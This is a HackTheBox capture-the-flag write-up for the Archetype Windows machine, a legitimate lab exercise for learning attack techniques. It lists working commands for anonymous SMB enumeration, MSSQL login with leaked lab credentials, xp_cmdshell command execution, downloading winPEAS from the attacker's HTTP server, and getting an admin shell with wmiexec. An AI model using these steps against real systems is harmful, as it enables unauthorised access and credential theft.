---
title: "HTB: Archetype Box"
date: 2026-11-28
description: "After finishing the HTB Starting Point machines, this was the first one I completed :)"
platform: "HackTheBox"
difficulty: "Easy"
tags: ["htb", "windows", "smb", "mssql", "impacket", "xp_cmdshell", "winpeas", "privesc"]
---


## Summary

| | |
|---|---|
| **Platform** | HackTheBox |
| **OS** | Windows |
| **Difficulty** | Easy |
| **Techniques** | Anonymous SMB enumeration, credentials exposed in a backup, MSSQL `xp_cmdshell` (RCE), enumeration with winPEAS, admin credentials in plain text, `wmiexec` |
| **Tools** | nmap, smbclient, impacket (`mssqlclient.py`, `wmiexec.py`), winPEAS, python `http.server` |


## Recon

After running a default nmap scan I found there was an open TCP service, Microsoft SQL Server 2017, open and running

I listed everything on SMB and there was ADMIN$, backups, C$ and a few other less relevant ones...

```
smbclient -L //server_ip -U%
```

What caught my eye the most was the backups share

```
smbclient -N //server_ip/backups
```

## Initial access

After logging in and running ls to see what was in there, I noticed a file that had the password for the Microsoft SQL Server: M3g4c0rp123

Now it was just a matter of using scripts to authenticate to the server

On github https://github.com/fortra/impacket/tree/master

There are several scripts made to exploit vulnerabilities in network protocols, and since Microsoft SQL Server fits into that I used the mssqlclient.py script

To use it, first go to the script's directory: /usr/share/doc/python3-impacket/examples

Right after, run the script:

python3 mssqlclient.py ARCHETYPE/sql_svc:M3g4c0rp123@10.129.68.43 -windows-auth

NOTE: Everything before the : defines the domain/user and whatever sits between the : and the @ defines the password

Here I could run commands on the machine using `xp_cmdshell "any command"`

## Privilege escalation

With that script I was inside the MSSQL server and had access to the machine, now it was time to escalate privileges, for that I used winPEAS.exe

First I opened a web server using python: python -m http.server

After that I grabbed winPEAS.exe from my machine using `wget http://server-ip/winPEAS.exe`, from there I just ran the script on the machine and saved the output to a txt

The output had the administrator's password

After that I logged into the machine as administrator but this time using another script from the impacket directory, wmiexec.py, since now I had the Windows administrator password and could get a shell directly, without going through mssqlclient.py.

python3 wmiexec.py administrator:'MEGACORP_4dm1n!!'@10.129.69.57

Done, machine pwned with administrator privileges, now all that was left was to grab the flags and be happy!

## Lessons learned

- **Anonymous SMB shares are gold.** Always test login without credentials (`-N` / `-U%`) and take your time going through every accessible share, backups and config files often hold passwords.
- **Found a credential = test it on every service.** The password from the backup file belonged to a service account (`sql_svc`) that gave direct access to MSSQL.
- **MSSQL with `xp_cmdshell` is RCE.** If the account has permission, you can enable `xp_cmdshell` and run commands on the operating system as the service user.
- **Impacket is essential in Windows environments.** `mssqlclient.py` for SQL Server and `wmiexec.py` / `psexec.py` to get a shell with valid credentials.
- **Automate privesc enumeration.** Spinning up an HTTP server with `python -m http.server`, downloading winPEAS on the victim and saving the output to a file saves a lot of time.
- **History and config files leak secrets.** The Administrator password was in plain text on the machine, always worth checking the PowerShell history (`ConsoleHost_history.txt`) and config files.
- **If one path gets stuck, switch tools.** When one access method fails, another protocol (WMI, SMB, WinRM) with the same credentials might work.
